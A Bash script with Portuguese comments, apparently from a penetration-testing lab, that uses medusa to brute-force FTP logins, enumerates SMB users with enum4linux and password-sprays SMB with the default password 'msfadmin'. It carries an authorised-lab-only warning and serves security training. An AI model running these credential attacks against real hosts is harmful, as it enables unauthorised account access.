#!/usr/bin/env bash
#
# ataques.sh — Script auxiliar para os cenários de força bruta do laboratório.
#
# ⚠️  USO EXCLUSIVO EM LABORATÓRIO ISOLADO E AUTORIZADO.
#     Rodar isto contra qualquer máquina que não seja sua é ilegal.
#
# Uso:
#   ./ataques.sh <IP_DO_ALVO>
# Exemplo:
#   ./ataques.sh 192.168.56.101
#
# Pré-requisitos no Kali: medusa, enum4linux, ftp
# ---------------------------------------------------------------------------

set -euo pipefail

ALVO="${1:-}"
DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
USERS="$DIR/wordlists/usuarios.txt"
PASS="$DIR/wordlists/senhas.txt"
OUT="$DIR/resultados"

if [[ -z "$ALVO" ]]; then
  echo "Uso: $0 <IP_DO_ALVO>" >&2
  exit 1
fi

mkdir -p "$OUT"
echo "[*] Alvo:      $ALVO"
echo "[*] Usuários:  $USERS"
echo "[*] Senhas:    $PASS"
echo "[*] Saída em:  $OUT"
echo

# ---------------------------------------------------------------------------
# Cenário 1 — Força bruta em FTP
# -t 4  -> 4 logins em paralelo (vá devagar; threads demais travam o serviço)
# -f    -> para no primeiro par válido encontrado por host
# ---------------------------------------------------------------------------
echo "===== [1/3] FTP (porta 21) ====="
medusa -h "$ALVO" -U "$USERS" -P "$PASS" -M ftp -t 4 -f \
  | tee "$OUT/ftp.txt"
echo

# ---------------------------------------------------------------------------
# Cenário 3 — Enumeração de usuários + password spraying em SMB
# Spraying = UMA senha testada contra MUITOS usuários (evita bloqueio por conta)
# ---------------------------------------------------------------------------
echo "===== [2/3] Enumeração SMB (enum4linux) ====="
enum4linux -U "$ALVO" | tee "$OUT/smb-enum.txt" || true
echo

echo "===== [3/3] Password spraying SMB (smbnt) ====="
# Testa a senha 'msfadmin' contra toda a lista de usuários:
medusa -h "$ALVO" -U "$USERS" -p "msfadmin" -M smbnt -t 1 \
  | tee "$OUT/smb-spray.txt"
echo

echo "[+] Concluído. Confira os logs em $OUT/"
echo "    (O cenário DVWA/web-form é manual — veja o README, pois depende do cookie de sessão.)"
